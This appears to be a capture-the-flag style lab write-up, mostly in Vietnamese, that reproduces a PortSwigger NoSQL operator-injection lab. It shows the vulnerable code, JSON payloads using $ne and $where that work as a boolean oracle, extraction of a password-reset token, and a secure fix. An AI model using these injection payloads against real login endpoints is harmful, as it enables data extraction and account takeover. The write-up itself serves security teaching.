# Exploiting NoSQL operator injection to extract unknown fields

## 1. Origin and objective

Lab này dựa trên [bài PortSwigger trích xuất unknown fields](https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields). Mục tiêu là tìm reset token của Carlos, đặt lại password rồi đăng nhập Carlos. Ứng dụng local là simulator giới hạn, không phải MongoDB.

## 2. Build and access the lab

Chạy trong thư mục lab:

```powershell
docker compose up --build -d
```

Mở http://localhost:8602. Có email client nhưng không thể xem mailbox Carlos. Dừng bằng docker compose down.

## 3. Source code analysis and root cause

Trong [app/app.py](app/app.py), `login()` parse JSON do client gửi rồi chuyển password tới `field_matches()`. Đoạn code cho thấy xử lý sai kiểu dữ liệu và predicate truy vấn field ẩn. Đây là simulator có giới hạn, không phải MongoDB server.

```python
submitted = await request.json()  # Source: JSON request body do client kiểm soát.
name = submitted.get("username")
user = USERS.get(name) if isinstance(name, str) else None

if user is None or not field_matches(
    submitted.get("password"), user["password"]  # Cho phép password có thể là object/operator.
):
    return page("<section>Invalid username or password</section>")

if MODE == "operator" and "$where" in submitted:  # Không từ chối field điều khiển query do client thêm.
    if not expression_matches(str(submitted["$where"]), user):  # Sink mô phỏng đánh giá predicate trên user document.
        return page("<section>Invalid username or password</section>")

if user["locked"]:
    return page("<section>Account locked</section>")  # Response này trở thành boolean oracle.
```

```python
def field_matches(given: object, stored: str) -> bool:
    if isinstance(given, dict):
        if set(given) == {"$ne"}:  # Object $ne thay đổi phép so khớp password.
            return stored != given["$ne"]
        if set(given) == {"$regex"}:
            return re.search(str(given["$regex"]), stored) is not None
        return False
    return given == stored
```

Tại `login()`, JSON do client gửi được đọc vào `submitted`. `password` đi tới `field_matches()` mà không bị giới hạn kiểu string: object `{"$ne":"invalid"}` được hiểu thành `stored != "invalid"`, giúp vượt kiểm tra password khi giá trị lưu khác `invalid`.

Tiếp đó, `$where` do client thêm được chuyển vào `expression_matches(..., user)`. Với tài khoản Carlos đang khóa, predicate đúng trả `Account locked`, còn sai trả `Invalid username or password`. Oracle này cho phép dò tên field và giá trị `passwordResetToken`, rồi dùng token ở `/forgot-password` để reset password và đăng nhập Carlos. Root cause là nhận operator/predicate từ input đăng nhập thay vì chỉ nhận dữ liệu scalar; simulator local chỉ mô phỏng các probe, không chạy MongoDB thật.

```mermaid
flowchart LR
    A["JSON do attacker gửi"] --> B["$ne match field password"]
    B --> C["Đánh giá $where trên document Carlos"]
    C --> D["Liệt kê tên field"]
    D --> E["Lấy reset token"]
    E --> F["Reset password"]
    F --> G["Đăng nhập Carlos"]
```

## 4. Reproduce the lab step by step

### Step 1 — Record the baseline

POST login Carlos với password string sai. Response là Invalid username or password.

### Step 2 — Confirm that the operator is interpreted

Gửi:

```json
{"username":"carlos","password":{"$ne":"invalid"}}
```

Object này nghĩa password khác invalid. Nó match giá trị đã lưu nên ứng dụng trả Account locked. Điều này xác nhận username match và object được xử lý như operator.

### Step 3 — Enumerate hidden field names

Thêm predicate:

```json
{"username":"carlos","password":{"$ne":"invalid"},"$where":"Object.keys(this)[4].match('^.{0}p.*')"}
```

Thứ tự object local là _id, username, password, email, passwordResetToken, locked. Index 4 là key đang được kiểm tra. Payload thử ký tự p ở vị trí 0; tiếp tục thay offset và ký tự ứng viên. Đoán đúng giữ response Account locked, sai chuyển thành invalid credentials.

### Step 4 — Extract the reset token

Thử ký tự tại một offset:

```json
{"username":"carlos","password":{"$ne":"invalid"},"$where":"this.passwordResetToken.match('^.{0}K.*')"}
```

Điều kiện hỏi ký tự offset 0 có phải K không. Thay offset và ký tự ứng viên để lấy hết token. Token seed local là K7mQ2pR8tV4xN6bA.

### Step 5 — Reset the password and solve the lab

Mở /forgot-password?passwordResetToken=K7mQ2pR8tV4xN6bA, đặt password mới rồi đăng nhập Carlos. Handler dùng token, xóa nó, mở khóa account; đăng nhập thành công đánh dấu solved.

## 5. Secure fix

Chỉ validate input scalar mong đợi rồi tự dựng query phía server:

```javascript
const input = loginSchema.parse(req.body);
const user = await users.findOne({ username: input.username });
if (!user || !verifyPassword(input.password, user.passwordHash)) {
  return genericLoginFailure();
}
```

Từ chối operator trong input đăng nhập và không dùng $where. Dùng lỗi login chung, password hash, reset token dùng một lần có hạn.

## 6. Conclusion

JSON không tin cậy thay đổi cấu trúc query và tạo boolean oracle trên field ẩn. Reset token biến việc đọc dữ liệu thành chiếm tài khoản.
